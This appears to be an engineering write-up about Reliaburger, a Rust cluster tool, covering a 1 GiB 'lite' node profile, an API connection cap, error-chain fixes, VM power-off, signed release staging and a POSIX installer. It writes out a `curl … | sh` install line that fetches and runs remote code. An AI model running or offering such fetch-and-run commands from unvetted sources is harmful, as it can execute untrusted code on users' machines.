What about one package list for the guest and the appliance? mkosi reads its `Packages=` from an INI-style file, not JSON, so generating one from the other would mean a build step for each. We kept the two files and made a test hold them together instead. `test_guest_images.py` parses `image/mkosi.conf` and fails if the guest's packages, less Buildah, aren't exactly the appliance's node packages. Buildah stayed guest-only, because the five-minute tour builds images on the laptop cluster, until the tour reached bare metal and the appliance got it too (chapter 15a, "A tour that couldn't build").

### A node in 1 GiB

Someone tried the quickstart on an 8 GiB MacBook Air with a browser open and
got `starting 1 VM(s) needs 4 GiB available memory`
([#2561](https://github.com/reliaburger/reliaburger/issues/2561)). The
downloads had all finished; memory was the only thing missing. The same wall
stood in front of Google's always-free `e2-micro`, which has 1 GB, because
setup over SSH wanted 2 GiB. "Try it on the smallest thing you have" is how a
home-lab tool wins people over, and we were turning the smallest things away.

The tempting answer is a second build: a `bun-lite` with features compiled
out. We didn't start there. A second binary doubles the release matrix, and
we didn't yet know whether it would buy anything. So the lite profile is one
switch on the same binary and the same cluster formats:

```sh
relish setup --quickstart --nodes 1 --profile lite
```

Setup does most of the work. A lite quickstart VM gets 1 GiB instead of 2,
preflight wants `nodes + 1` GiB instead of `2 * nodes + 2`, and over SSH the
floor drops from 1,900 MiB to 900, since a "1 GB" cloud VM reports a little
under a GiB. The node's config gets one new key, `[resources] profile =
"lite"`, plus metrics sampled every 60 seconds instead of 10. Those intervals
were already keys, so setup writes them out where an operator can see and
change them, rather than having Bun quietly override them.

The profile itself is a two-variant enum, and that's where Rust's `serde`
earns its keep:

```rust
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub enum NodeProfile {
    #[default]
    Standard,
    Lite,
}
```

`rename_all = "lowercase"` makes the TOML say `"lite"`, and any other string is
a parse error, not a silently ignored typo. `#[default]` on a variant (stable
since Rust 1.62) is what `#[derive(Default)]` returns, so a config without the
key is a standard node. On the field we add
`skip_serializing_if = "NodeProfile::is_standard"`: a standard node's rendered
config doesn't grow a line nobody asked for. In Go you'd reach for a string
constant and an `if` in a validation function; here the type system holds the
list of profiles, and every `match` on one has to handle both.

Bun reads the profile for the one thing that had no key: its metrics buffer.
A standard node keeps at most 1,000,000 unflushed rows before shedding the
oldest. That's about 200 MB, and you only reach it when flushes keep failing,
say on a full disk. That's a bad day on any node, and on a 1 GiB node it's an
OOM kill. A lite node keeps 100,000. (At first a lite node also flushed at
10,000 rows rather than 50,000. From 0.4.0 every node flushes at 10,000, for
the memory reasons in "Writing less" in chapter 6, so that difference is
gone.)

The profile also travels to `relish status`. Each node's share of the cluster
summary (chapter 19) now says which profile it runs, with
`#[serde(default)]` on the field so a share that doesn't say counts as
standard, and the summary counts them like versions. A cluster with a lite
node gets a `profile` line saying what lite changes; an all-standard cluster
gets nothing, so the screen everyone already knows doesn't change. Mixed
clusters work, since the profile is per node; no gossip or Raft message
changed, so nothing had to bump `protocol` in `src/compatibility.rs`.

What we left alone is as much a decision as what we changed. The issue
suggested dropping `reserved_memory` from 512 MiB to 192. But the budget is
about 200 MiB for the OS and up to 250 MiB for Bun at its peak, so reserving
less would let the scheduler promise workloads memory the node doesn't have.
We kept 512 MiB, which leaves a 1 GiB node about 450 MiB for apps, the issue's
own target. We didn't turn on zram or put `MemoryMax=` on Bun's unit: one
changes a machine the operator owns, the other turns a slow leak into a
restart loop, and Bun's unit already says `OOMScoreAdjust=-900`, so the kernel
kills a workload first. And builds stay on. The issue wanted them off, as the
biggest peak a node has, but the tour's second command is `relish build`, and
Buildah runs as its own process: if a build runs a small node out of memory,
it's the build that dies.

The upgrade path didn't need anything either. The 0.2.0 soak had Bun OOM-killed
holding a 114 MB release several times over (#892), and since 0.2.0 the
candidate streams to disk as it arrives. A lite node was the place to prove it
stays fixed, which brings us to the numbers.

We built release binaries of the branch, booted a one-node lite quickstart,
and sampled Bun's `VmRSS` and `VmHWM` (its peak since it last exec'd) from
`/proc` inside the VM
([record](../qualification/2026-12-01-lite-profile-1gib-node.md)). Idle, Bun
sat at 110–121 MiB. The tour's `relish build` finished in 55 seconds, both
platforms, which settled the builds question. With all twelve of the tour's
containers on that one node, Bun held 104 MiB. So the runtime profile was
enough: no `bun-lite` needed.

The surprise was in the kernel, not in Bun. A minute after the tour's apps
came up, `dmesg` filled with `nf_conntrack: table full, dropping packet`. The
kernel sizes its connection-tracking table from memory, and a 1 GiB VM gets
7,680 entries. The counter calls six layers for every burger and the diner
orders twice a second, each a fresh connection that lingers in `TIME_WAIT`
for two minutes: about 6,000 entries, plus DNS, and the table was full. On a
2 GiB node there's twice the room and the tour spreads over three of them,
which is why nobody had seen it. A lite VM now gets 65,536 entries, set as a
module option so it holds whenever the module loads, which costs at most
about 20 MB of kernel memory when every entry is in use. On the next run
node 1, which serves ingress, held 23,040 of them, three times what the
default would have allowed, and dropped nothing.

The other surprise was the upgrade. The candidate arrived, the signature
check passed, and the new Bun started. A minute later it reverted itself:
`gossip did not rejoin within 60 seconds`. A replacement proves it's healthy
by hearing a gossip acknowledgement from a peer, and a one-node cluster has
no peer to hear from. That's true of every `--nodes 1` cluster, standard or
lite, and it gets its own fix. On three lite nodes the same upgrade walked the
cluster and committed on every node, with Bun's peak at 240 MiB on the
leader, most of it the candidate's file pages read through the signature
check's memory map, which the kernel can drop when it needs them. No node
was OOM-killed.

The biggest cost on a busy lite node, it turned out, isn't Bun at all. Each
container keeps a `runc` process for its lifetime, about 10 MiB each: twelve
containers, 117 MiB. That's the next thing to look at if 1 GiB nodes are to
run more than a tour.

#### A ceiling on the API's connections

The measurement covered what a node does on a good day. The issue also asked
about a bad one: a client, or a script gone wrong, that opens connections to
the API faster than it closes them. Each open connection costs Bun its TLS
session and Hyper's buffers, about 32 KB idle (chapter 3 measured it after
fixing the write buffer that once made it megabytes), and a busy one more.
Ten thousand of them is a third of a 1 GiB node.

Chapter 3 gave the ingress a cap on open connections and kept the API
uncapped on purpose: while you debug a flood, the last thing you want is an
API that quietly turns you away. On a 2 GiB node with room to spare that
still holds. On a 1 GiB node the flood doesn't end with a slow API, it ends
with the kernel killing something, and an API that's gone is harder to debug
than one that's full. So a lite node caps its API at 256 open connections,
and a standard one still doesn't:

```rust
pub fn api_max_connections(self) -> Option<usize> {
    match self {
        NodeProfile::Standard => None,
        NodeProfile::Lite => Some(LITE_API_MAX_CONNECTIONS),
    }
}
```

`Option<usize>` says "a number, or no limit" in the type, rather than with a
sentinel like `0` or `usize::MAX` that every caller has to know about. Bun
turns it into a `tokio::sync::Semaphore` and gives the standard case every
permit tokio allows, `Semaphore::MAX_PERMITS`, so one accept loop serves
both profiles and there's no second code path to test.

The plain-TCP listener already had a capped version,
`serve_router_plain_capped`, from the ingress work. The API normally runs
over TLS, and its loop had none, so `serve_router_over_tls_capped` takes the
same semaphore. It takes a permit with `try_acquire_owned` straight after
`accept`, before the handshake, because the handshake is the expensive part:
a cap that only counted finished handshakes would let a flood of half-open
connections through. With no permit free, `continue` drops the socket, which
closes it. With one, the permit moves into the connection's task and comes
back when that task ends, however it ends. The test,
`a_capped_tls_listener_closes_connections_over_the_cap`, holds the one slot
with a bare TCP socket that never says hello, checks that a second connection
is closed at once, then drops the first and waits for a third to be kept.

Why 256? It's a judgement, not a measurement. At the idle cost it's about
8 MB. The busiest API node we've measured, the 0.2.0 soak's, held 220 to 320
descriptors under a job load no lite node is sized for, most of them idle
connections Lima's port forwarder never closed; since chapter 3's deadlines,
those close after 75 idle seconds. We haven't counted what a lite cluster
holds, which the 12-hour soak on a 1 GiB node will tell us. A lite node
lists the cap in `relish status`'s `profile` line, next to the metrics
buffer, so an operator who's turned away can see why.

### Status from any node

A one-replica app can run on the third VM while your CLI connects to the first.
The old `relish status` asked only that first agent and printed “no workloads
running”. The request succeeded; the answer was still misleading.

The CLI now requests `/v1/status?cluster=true`. Bun collects its own instance
statuses, then asks the other known members for their local `/v1/status`.
Keeping the leaf endpoint local prevents recursive fan-out. Internal requests
reuse the cluster's HTTPS client and service bearer. Each row carries its node
name, so identical node-local instance IDs remain distinguishable.

The collector runs at most eight peer requests concurrently and puts a deadline
around each complete response, including its body. An unresponsive member makes
the operation fail with that node's name. An empty list should mean no workloads,
not that we silently dropped the machine running them. We test this with a
listener that accepts connections but never sends an HTTP response, as well as
three real agents queried from each node.

### A browser connection without copying the administrator token

The managed cluster API uses a private CA. Relish already knows that CA and the
operator's token, but a fresh browser knows neither. `relish dashboard` now opens
a read-only connection through a temporary loopback HTTP server in the CLI.
Relish continues to verify Bun's CA; the browser doesn't need a system trust-store
change.

The command prints and opens a one-use link containing a fresh random nonce.
The local server exchanges it for a separate HttpOnly, SameSite=Strict cookie
and redirects to `/`. Neither value is the cluster token. The server checks its
exact loopback Host and Origin, refuses cross-site requests and accepts only GET
and HEAD. The upstream bearer stays in Relish. Browser cookies and Authorization
headers aren't forwarded, redirects aren't followed, and response bodies stream
without whole-response buffering. Ctrl-C cancels those streams and closes the
browser connection while the cluster keeps running.

We use `AtomicBool` to consume the launch link once even if two requests arrive
concurrently. `Arc` lets cloned request state share that same flag. Each process
gets fresh random values, and the cookie name includes the listening port so two
local dashboard sessions don't overwrite one another's cookies.

The tests cover single-use exchange, cookie attributes, missing sessions, foreign
origins, DNS rebinding through a forged Host, mutation refusal, and a real upstream
HTTP server. That server verifies it received the saved CLI credential and never
the browser's supplied cookie or bearer.

The live browser check found another difference between a local build and a
copied binary. By default, `rust-embed` reads assets from the source tree in
debug builds. The qualification VM has no source tree, so its CSS and JavaScript
returned 404. We enable the crate's `debug-embed` feature as well as compression.
Cargo features select optional crate behaviour at compile time; here both debug
and release builds carry their assets. A development binary should exercise the
same standalone packaging contract as the release.

### Scripts read exit codes, not sentences

A script that runs `relish local status` can't read our intentions. It sees an exit code. The first version printed "Missing" or "API not ready" and still exited 0. Now every owned VM gets a condition:

```rust
pub enum NodeCondition {
    Ready,
    Missing,
    NotRunning { vm_state: String },
    ApiNotReady { reason: String },
    Unknown { reason: String },
}
```

Unlike a C enum, a Rust variant can carry its own fields, so "not running" arrives with the state Lima reported. The command prints every node and exits 1 unless all are `Ready`. `Unknown` counts as unhealthy: if we couldn't look, we can't claim it's fine. The older `relish dev` commands likewise validate their saved state file (cluster name, node list, VM ownership) before touching Lima, because parsing JSON proves we have Rust values, not that they describe *our* cluster.

#### When there's no cluster at all

The exit code was right in one case where the words weren't. After `relish
local destroy --name laptop --yes`, `relish local status --name laptop` printed
this and exited 1 (#2577):

```text
error: cluster initialisation failed: No such file or directory (os error 2): No such file or directory (os error 2)
```

It's true that there's no cluster. But it reads like a crash, and it says the
same thing twice. Three small mistakes stacked up to produce it.

The first was that nothing asked whether the cluster exists. `Operation::load`
went straight to `std::fs::canonicalize` on the cluster's directory, and the
operating system's `ENOENT` came back as a bare `io::Error`. A destroyed
cluster is even subtler: `destroy` keeps the directory and its
`operation.lock` (deleting a lock file is a race, as the uninstall section
below explains), so the lock opens fine and only `state.json` is missing. So
the state file is what says the cluster exists, and `load` checks for it
first:

```rust
if !root.join("clusters").join(name).join("state.json").is_file() {
    return Err(RelishError::LocalClusterNotFound {
        name: name.to_string(),
        others: cluster_names(root),
    });
}
```

`others` lists the clusters this machine does have, so a typo in `--name`
shows the right name next to the wrong one.

The second was the label. `relish local` returns an `anyhow::Error`, and the
command line turned every one of them into `RelishError::InitFailed`, whose
message starts "cluster initialisation failed". That's the wrong words for
`status`, `stop` or `destroy`. Now a missing cluster keeps its own variant,
found with `error.downcast_ref::<RelishError>()`. `downcast_ref` is how you
ask an `anyhow::Error`, which hides the concrete type behind a trait object,
"are you secretly one of these?" It answers with an `Option<&RelishError>`,
so `if let Some(...)` both checks and unpacks. Anything else becomes a plain
`RelishError::Local` with no prefix.

The third was the doubling, and it wasn't local to this command at all. A
Rust error can point at the error that caused it: the
`std::error::Error` trait has a `source()` method, roughly Go's `Unwrap()`.
anyhow's `{:#}` format walks that chain and joins each link with `: `. Our
`RelishError::Io` was declared like this:

```rust
#[error("{0}")]
Io(#[from] std::io::Error),
```

`thiserror` reads `#[from]` as "this field is the source", and `"{0}"` prints
the same field as the message. So the variant printed the I/O error *and*
handed it on as its cause, and every chain walk printed it twice. The fix is
`#[error(transparent)]`, which forwards both the message and `source()` to
the inner error, so the wrapper adds nothing to the chain. Fourteen variants
across the crate had the same shape. A test in `tests/suite/error_chains.rs`
read every `.rs` file under `src/` and failed on `#[error("{0}")]` above a
`#[from]` or `#[source]` field, so a new one couldn't creep back.

A cold review then pointed out that the test checked a narrower rule than
its own doc comment stated. `"failed to parse TOML: {0}"` over a `#[from]`
field doubles under `{:#}` just the same, and so does a field merely *named*
`source`, which thiserror treats as the source without any attribute:

```rust
#[error("failed to read config file {path}: {source}")]
ReadFile { path: PathBuf, source: std::io::Error },
```

A doc comment between the two lines, or a variant over several lines, also
slipped past a line-by-line match. So the test now parses each file with
`syn`, the parser the blocking-call rule uses (chapter 15), and visits
every enum variant and struct: it reads the `#[error(...)]` format string,
works out which fields thiserror makes the source (`#[from]`, `#[source]`
or the name `source`), and fails when the message prints one of them as
`{0}`, `{source}`, `{field:?}` or a `.0` argument. A second test feeds it a
made-up file with every shape, doubled or not, so the scanner itself is
tested.

It found 79 more. `transparent` would have fixed them by dropping the
prefix, but then `{}` (what a Bun log line or an API error body prints)
would lose "failed to parse TOML", and those messages are what users see.
So each kept its message, and lost the link instead: an error that says its
cause in its own message doesn't also return it from `source()`. Every
error in the crate already follows that half of the rule (none prints only
a label and leaves its cause to `source()`), so cutting the link loses
nothing a chain walk would have shown. A `source` field became `cause`.
`#[from]` was harder, since thiserror's `#[from]` always makes its field the
source too, and the `From` it writes is what lets `?` convert an
`io::Error`. We write those `From` impls with a small declarative macro in
`src/error_chain.rs`:

```rust
macro_rules! cause_from {
    ($($(#[$attribute:meta])* $error:ident :: $variant:ident ( $cause:ty )),+ $(,)?) => {
        $(
            $(#[$attribute])*
            impl From<$cause> for $error {
                fn from(cause: $cause) -> Self {
                    $error::$variant(cause)
                }
            }
        )+
    };
}
```

`macro_rules!` matches its input against patterns, like a `match` over
syntax. `$error:ident` captures an identifier, `$cause:ty` a type, and
`$(...),+` repeats for each comma-separated entry. `$(#[$attribute:meta])*`
lets an entry carry a `#[cfg(...)]` onto its `impl`. The body expands once
per entry, so
`cause_from!(ConfigError::TomlParse(toml::de::Error))` becomes exactly the
`impl From` you'd write by hand. Unlike a C macro, it works on parsed
tokens, not text, so it can't capture a stray identifier or break operator
precedence.

aya's `MapError` was the exception. Its message names the syscall,
"`bpf_map_update_elem` failed", and returns the errno from `source()`, so
cutting that link would have hidden the errno. Those four variants print
the whole chain in their message with `crate::error_chain::joined(.0)`, the
helper Ketchup already had for reqwest errors, now shared. Their `{}` gains
the errno. Every other message prints exactly what it did.

Now the same command says one thing:

```text
error: no local cluster named "laptop"; create it with `relish setup --quickstart`
```

and exits 5, the code `not_found` has in the agent envelope. With `-o json`
it prints that envelope on stdout, `ok: false` with `error.code` set to
`not_found` and the create command in `hint`, because an agent matches codes,
not sentences. The successful `-o json` answer stays the plain status object
the qualification scripts already read; only the failure is an envelope, so
an agent tells the two apart by whether `ok` is there. The review noticed
that `start`, `stop` and `destroy` also exited 5 for a missing cluster, but
printed only the human line on stderr, so an agent that saw exit 5 found
nothing on stdout. They now print the same envelope, with `command` set to
`local start`, `local stop` or `local destroy`. A
cluster that exists but isn't ready still exits 1, so a script can tell "no
such cluster" from "not healthy yet". The tests run the real `relish` binary
against an empty `RELIABURGER_HOME` and against a destroyed cluster's
leftovers, and compare stderr byte for byte, which is what catches a message
printed twice.

The tutorial's "lose a node" step used to mean typing a `limactl` path and a
generated VM name. Now it's `relish local stop node-3`. `select_node` accepts
the name `relish nodes` prints (which is the VM name), a number from 1 or
`node-N`, and an unknown selector lists the valid ones. Stopping one node goes
through a pure function first, `stop_consequences`, which returns a sentence
for each reason the stop deserves a second thought: node 1 carries every host
port forward, and a stop that leaves fewer than a majority running takes the
council's quorum with it. Any reason means `--yes`. We didn't refuse outright;
killing the node the CLI talks to is a perfectly good experiment, just not one
you want to run by typing the wrong digit. The tests drive a fake `limactl`, a
five-line shell script that logs its arguments and answers `list --json` from
a file, so they can assert exactly which VM was stopped and that a refused
stop touched nothing.

#### Why stop powers off from inside

For months, `relish local stop` ran `limactl stop` and printed `stopped` for
each node. It looked fine. Then the 0.2.1 soak stopped a whole cluster
gracefully, started it again, and one node couldn't open its Raft store
(#1024). The journals told the story: the previous boot ended mid-sentence,
with no systemd shutdown lines at all, and the kernel ran ext4 recovery on the
next boot. Every "graceful" stop had been a power cut.

Lima's vz driver stops a VM by calling `RequestStop()`, the virtual
machine's equivalent of a short press on the power button. Our Linux guests ignore it. Lima waits 30
seconds, logs `fatal: vz timeout while waiting for stop status` and kills the
VM. So now `Lima::power_off` asks the guest itself:

```rust
let request = self
    .command(&["shell", name, "sudo", "systemctl", "poweroff", "--no-block"])
    .await;
```

systemd stops `bun` (which logs `shutdown complete`), unmounts the disks and
powers off in a few seconds. `--no-block` queues the shutdown and returns at
once, so the SSH session closes before systemd takes the network down under
it. Then we poll `limactl list` until the VM reads `Stopped`,
inside a `tokio::time::timeout` of two minutes. Only if the guest shell fails,
or the guest is still up when the timeout fires, do we fall back to
`limactl stop`, and we say so on stderr, because a silent power cut is how we
got here. `relish dev stop` uses the same method. The deliberate power-off
faults in the release harness keep `limactl stop --force`: there a power cut
is the point.

The tests use another fake `limactl`. When the guest "obeys", its `shell`
call rewrites the status file to `Stopped`; when it doesn't, the status stays
`Running` and the test passes a 300 ms deadline, then checks that the next
call was `stop`. A third test makes the shell fail and expects the fallback
straight away.

`--no-block` narrows the race but doesn't close it. Re-recording the homepage
tour for 0.3.6, the "Lose a node" step printed `could not power rb-…-3 off
from inside (Lima command failed (exit status: 255): ); falling back to
limactl stop` (#2935). The node had stopped, and the fallback did nothing
harmful, but the message was wrong. Exit status 255 is ssh's own: the
connection dropped, which is what happens when the guest beats ssh to
closing the session. The request had worked.

To tell that apart from a real failure, `power_off` needs the exit code, and
an `anyhow::Error` only carries text. So `Lima::run` now returns a small
typed error, `CommandFailed`, defined with `thiserror`, and wraps it in
`anyhow` as before. Callers that only print it see the same message. The
one caller that cares asks for it back with `downcast_ref`, which is
`anyhow`'s way of checking "is the error inside this box a
`CommandFailed`?", much as `errors.As` does in Go:

```rust
fn is_dropped_session(error: &anyhow::Error) -> bool {
    error
        .downcast_ref::<CommandFailed>()
        .is_some_and(|failed| failed.code == Some(SSH_CONNECTION_LOST))
}
```

`code` is an `Option<i32>` because a process killed by a signal has no exit
code at all. A dropped session is then handled like success: we wait for
`Stopped`, and only print and fall back if the guest is still up at the
deadline. Any other exit code still falls back at once. Two more tests make
the fake `limactl` exit 255, once with a guest that stops, which must not
call `stop`, and once with one that doesn't, which must.

Numbers are the other trap. `relish fault --duration 5m` must fit the request's seconds field:

```rust
let seconds = mins.checked_mul(60).ok_or_else(|| RelishError::ApiError {
    status: 0,
    body: format!("duration {s} exceeds the supported seconds range"),
})?;
```

Rust integer overflow panics in debug builds and silently wraps in release builds. `checked_mul` returns `Some(product)` when the result fits and `None` when it doesn't, and `ok_or_else` turns `None` into our error. Delays convert to nanoseconds with `u64::try_from(duration.as_nanos())` for the same reason: `as_nanos()` returns a `u128`, and an `as u64` cast would quietly drop the high bits and inject a different delay.

### Ship the bytes you tested

If a laptop test passes with one binary and the release tag then builds it again, we've tested one executable and published another. So the candidate workflow builds and signs once, from a commit on `main`, and records every asset's SHA-256 in `candidate.json`. Promotion checks the saved candidate against the digest kept at qualification time and publishes those exact bytes, with no compiler or signing key involved. It does hold a token that can write releases, so it runs only from `main` with `main`'s scripts and treats the tag strictly as data. Our first version ran the tagged tree's `candidate.py`, which let anyone who could push a tag hand that token a script of their own.

There's a gap in that story, though. The thing a new user actually runs is `curl … | sh`, and until something is published at an HTTPS address, nobody can run it. Promote first and test afterwards? Then the first person to try the one-line install is whoever reads the announcement. So there's a dress rehearsal. `stage.yml` takes the same candidate run and digest that promotion takes, verifies the download with the same `candidate.py` code, and publishes the unchanged files as a GitHub pre-release. The installers already accept `RELIABURGER_RELEASE_BASE_URL`, and `relish setup` redirects only that version's release URLs to it, so the staged directory behaves exactly like the real one while every version string inside still says `v0.1.0`.

The tag was the interesting decision. `v0.1.0-staging.123` reads nicely and is valid semver, which is exactly the problem: it matches every `v*` pattern, and promotion's own check (`v1.2.3` with an optional suffix) would accept its shape. So staging tags start with the word instead, `staging-v0.1.0-<run>-<attempt>`. Promotion's pattern, `candidate.py`'s version check and anything else that expects a release tag refuse it without being told about staging at all, and promotion refuses any tag containing "staging" for good measure. A pre-release is never GitHub's "latest", so Bun's default metadata URL can't find it either.

Re-running the workflow is safe. If the pre-release is published, it only re-checks GitHub's stored digests against the record. If an earlier run died with an unpublished draft (nobody can have installed from that), it deletes the draft and starts again. If the published bytes differ, it stops and touches nothing, because somebody might be halfway through qualifying them. Then `scripts/release/qualify-staged-install.sh` runs the real pipeline on each laptop in the matrix, in a throwaway `RELIABURGER_HOME`, and writes down the timings and every downloaded digest.

One small friction took a while to notice. The digest qualification keeps is
the SHA-256 of `candidate.json`, and the build put it in exactly one place:
the job summary, which is a page for a browser, not something `gh` prints.
So whoever ran the qualification from a terminal (usually an agent) did the
obvious thing and downloaded the whole candidate, about 2 GB of binaries and
guest images, to hash one small JSON file. Now the `candidate` job also
`echo`es `Qualification manifest SHA-256: <digest>` into its log, where
`gh run view --log | grep` finds it, and uploads `candidate.json` alone as a
second artefact, `candidate-manifest-<commit>-<attempt>`, kept for a day.
Neither is trusted more than the summary was. They come from the same run,
and `stage.yml` and promotion still download the full candidate and check
every byte against the digest the operator hands them.
`scripts/release/test_build_workflow.py` reads `build.yml` and checks all
three: the log line, the one-day manifest artefact, and the 90-day full
candidate that still carries the real weight.

### `| sh`, not `| bash`

The homepage tells you to pipe the installer to `sh`. Our first installer said `bash` on its first line and used `[[ … =~ … ]]` to validate the version and the mirror URL, so `curl … | sh` failed on Ubuntu and Debian, where `sh` is dash, and in any container image with busybox. Bash's features were convenient. They weren't necessary.

Both scripts are now plain POSIX sh. A regular expression becomes a `case` pattern: `https:///*|*[?#@\\[:space:]]*` rejects an empty host and any credentials, query, fragment, backslash or whitespace, and `https://?*` accepts the rest. The version check first rejects every character outside `[A-Za-z0-9.-]`, which includes newlines, so the `grep -E` that checks its shape sees exactly one line and can't be fooled by a second.

`set -o pipefail` isn't POSIX either. Without it a pipeline's status is its last command's, so a failed `sha256sum | awk` looks like success with empty output. We don't rely on the status: the result is compared with the pinned digest, and an empty string never matches. That's the pattern throughout: every pipeline ends in a check that fails closed.

The body sits in a `main` function called on the last line. A piped shell executes the script as it arrives, so a download cut off halfway through would otherwise run half an installer. With the function, a truncated script defines nothing and runs nothing.

The packaging tests run both scripts under every POSIX shell they find, with a fake `curl` that serves fixtures, and under `shellcheck -s sh` when it's installed. On a Mac, `sh` is bash pretending to be POSIX, and it forgives things dash won't, so the tests run `dash` too when it's there (it ships with macOS).

### Saying what it's downloading

The first installers fetched everything with `curl --silent`. That keeps a CI log tidy, and on a fast connection nobody notices. On a slow one, the 40 MB `relish` download meant several minutes of a blinking cursor, and the maintainer, who wrote the thing, sat there wondering whether it had hung. If the author can't tell, a new user certainly can't.

Now every download announces itself first, with what it is, the version, the platform and the size: `Downloading relish v0.1.3 for macos-aarch64 (37.2 MiB)...`. Where does the size come from? `package.py` already reads each binary to pin its SHA-256 into the installer, so it writes the byte count next to it. No extra request, and no trusting a `Content-Length` header from a redirect. The bootstrap fetches a script of a few kilobytes, so it skips the size rather than spend a round trip on a `HEAD` request. When the download finishes there's a line with the bytes and the seconds it took, and each retry says how much had already arrived and which attempt comes next.

The bar itself is curl's `--progress-bar`, but only when standard error is a terminal (`[ -t 2 ]`). The bar redraws itself with carriage returns, which a terminal turns into animation and a log file turns into one enormous line of hashes. Piped into `tee`, as `qualify-staged-install.sh` does, the installer prints the plain lines and nothing else. A test feeds the installer's output through the same `grep` and `sed` that script uses, so a chattier installer can't quietly break qualification.

Both scripts now carry the same `download` helper, word for word. Keeping two copies of a shell function in step by hand is how one of them ends up with a bug the other fixed, so a test compares them.

### One Mac, not two

Until 0.2.1, every release carried two macOS CLIs: `relish-macos-aarch64` for
Apple silicon and `relish-macos-x86_64` for Intel. Nobody ever installed the
Intel one end to end. Every staged install, soak and tour ran on Apple
silicon, so each release shipped a binary that only a compiler had looked at.
Meanwhile it cost the most of anything we built: Intel macOS runners
(`macos-15-intel`) are the scarcest on GitHub Actions, and 0.2.1's candidate
build waited over an hour for one. On a Mac the cluster runs in Linux VMs
anyway, so the CLI was the only thing the Intel build gave anyone. From 0.2.2
it's gone ([#1018](https://github.com/reliaburger/reliaburger/issues/1018)).
The x86_64 guest image stays, because Linux x86_64 hosts boot it.

Dropping a platform means three lists in step: the build matrix in
`build.yml`, `PLATFORMS` in `package.py` (which signs every binary and which
`candidate.py` reads to decide what a complete candidate contains), and the
installer's `case` on `uname`. A new test in `test_build_workflow.py` reads
the matrix out of `build.yml` and checks it builds exactly what `PLATFORMS`
signs, so the next time one list changes without the other, a test says so
instead of a release candidate that waits for a binary nobody builds.

The installer can't just fall through to "unsupported platform" on an Intel
Mac. That person needs to know what to do next, so it says: use a Linux host,
or install 0.2.1, the last release built for Intel Macs, with
`RELIABURGER_VERSION=v0.2.1`. There's a trap, though. A Terminal running under
Rosetta (Apple's x86_64 translator) sees `uname -m` print `x86_64` on an Apple
silicon Mac. Trusting `uname` would turn away people with perfectly good
hardware. So on `Darwin-x86_64` the installer asks the hardware instead:
`sysctl -n hw.optional.arm64` prints `1` on Apple silicon, even under
Rosetta, and an Intel Mac doesn't have that key at all. Apple silicon gets
the native arm64 build, which runs fine from a translated shell. The tests
fake both answers, plus the missing key, and check that an Intel Mac never
reaches a download or creates `~/.reliaburger`.

### Asking what you want

Until 0.2.2 the one-liner on the homepage piped the installer to a bare `sh`,
and it did one thing:
install `relish`, then build three Lima VMs on your laptop. That's a fine
first five minutes. But it looked like *the* way to install Reliaburger, and
someone with three Linux servers waiting would reasonably run it there and get
a laptop cluster they didn't ask for
([#670](https://github.com/reliaburger/reliaburger/issues/670)).

Reliaburger will eventually install in three ways: a development cluster in
Lima on a laptop, `bun` on machines you already have, and machines netbooted
straight into a cluster. Only the first two exist today, and none of them is
production quality before 1.0.0. So the installer now asks. The homepage line
is `curl -fsSL https://reliaburger.com/install.sh | sh -s -- --laptop`; `sh -s`
reads the script from standard input, and everything after `--` becomes its
arguments. With no flag at all, both the bootstrap and the versioned installer
print the choices (`--laptop`, `--install-only` with a pointer to the Linux
servers guide, netbooting as future work, and the not-for-production line) and
exit. Nothing downloads, and `~/.reliaburger` isn't created.

Which exit status? We picked 2, the conventional "you used me wrong". Zero is
friendlier at a prompt, where nobody sees the status anyway. But old CI scripts
and blog posts say `curl … | sh && relish apply …`, and with zero that `&&`
carries on as if there were a cluster. An unknown option also gets 2, with the
usage. Any option after `--laptop` that the installer doesn't know still goes
to `relish setup --quickstart`, so `sh -s -- --laptop --nodes 1` works as
before. Before `--laptop`, `--nodes` is just an unknown option.

The Intel Mac check from the previous section runs before any of this, so an
Intel Mac hears about Intel Macs, not about modes. Its advice now reads
`RELIABURGER_VERSION=v0.2.1 sh -s -- --laptop`, which raised a compatibility
question. The bootstrap on the website is shared by every release, but 0.2.1's
installer has never heard of `--laptop`. It hands options it doesn't know to
`relish setup`, which refuses them. So the bootstrap checks the version it's
about to fetch and, before 0.2.2, drops the flag:

```sh
for argument do
  shift
  [ "$argument" = --laptop ] || set -- "$@" "$argument"
done
```

POSIX sh has no arrays, only the positional parameters. `for argument do`
iterates over a copy of them taken when the loop starts, so the body can
`shift` each original off the front and `set --` the keepers back onto the
end. The same shim covers the window between merging this change and
promoting 0.2.2, while the bootstrap's default still names 0.2.0.

The explanation lives in both scripts, because the bootstrap must answer
before it downloads anything. Two copies of a function drift, so a test
compares them, the same way it compares the `download` helpers.

### Getting onto `PATH` without editing your files behind your back

An installer that ends with "now add this directory to PATH" has handed you homework, and the next command in the tutorial fails until you do it. But an installer that quietly appends to your `.zshrc` has edited a file you care about without asking. We wanted neither.

The binary always lives in one place we own, `~/.reliaburger/bin`. Then there are three cases. If that directory is already on `PATH`, there's nothing to do. If `~/.local/bin` is on `PATH` (most Linux desktops, and plenty of Macs), we put a symbolic link to the binary there. Otherwise we print the one line your shell needs, choosing the file by `$SHELL`: `~/.zshrc` for zsh, `~/.bash_profile` for bash on macOS (Terminal starts login shells, which don't read `.bashrc`), `~/.bashrc` on Linux, and `fish_add_path` for fish. Then we ask whether to add it.

Why a link rather than a second copy? One real file means one checksum to verify, one atomic rename on upgrade, and an uninstaller that can tell our link from someone else's `relish`: it only removes a link that points into the store. For the same reason the installer never replaces anything already at `~/.local/bin/relish` unless it's our own link.

Asking has a catch. With `curl … | sh`, the shell's standard input *is* the script, so `read` would swallow the next line of the installer instead of your answer. We ask on `/dev/tty`, the controlling terminal, and only if the subshell `(exec </dev/tty)` can open it; in CI or over a pipe with no terminal, we print the line and move on. The default answer is no, the line is added at most once, and `--no-modify-path` keeps everything inside `~/.reliaburger`. The tests give the installer a pseudo-terminal as its controlling terminal and type the answer, which is the only honest way to exercise that prompt.

